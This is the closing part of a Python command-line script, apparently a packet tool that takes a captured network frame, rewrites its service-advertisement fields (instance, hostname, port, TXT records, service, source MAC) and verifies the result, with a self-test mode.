                         "none, meaning the frame is printed as hex on stdout.")
    a = ap.parse_args()

    if a.selftest or not (a.in_hex or a.in_file):
        selftest()
        return 0

    frame = bytes.fromhex(a.in_hex) if a.in_hex else open(a.in_file, "rb").read()
    fcs = 0 if a.no_fcs else detect_trailer(frame)
    print("detected trailer: %d bytes" % fcs)
    print("--- template ---")
    verify(frame, fcs=fcs)
    out = rewrite_frame(
        frame, fcs=fcs,
        instance=a.instance.encode() if a.instance else None,
        hostname=a.hostname.encode() if a.hostname else None,
        port=a.port,
        txt=[t.encode() for t in a.txt] if a.txt else None,
        service=a.service,
        src_mac=bytes.fromhex(a.src_mac.replace(":", "")) if a.src_mac else None)
    print("\n--- rewritten ---")
    ok, _ = verify(out, fcs=fcs, expect_service=a.service,
                   expect_instance=a.instance.encode() if a.instance else None,
                   expect_hostname=a.hostname.encode() if a.hostname else None,
                   expect_port=a.port)
    if a.out_file:
        open(a.out_file, "wb").write(out)
        print("wrote", a.out_file)
    else:
        print("\n" + out.hex())
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
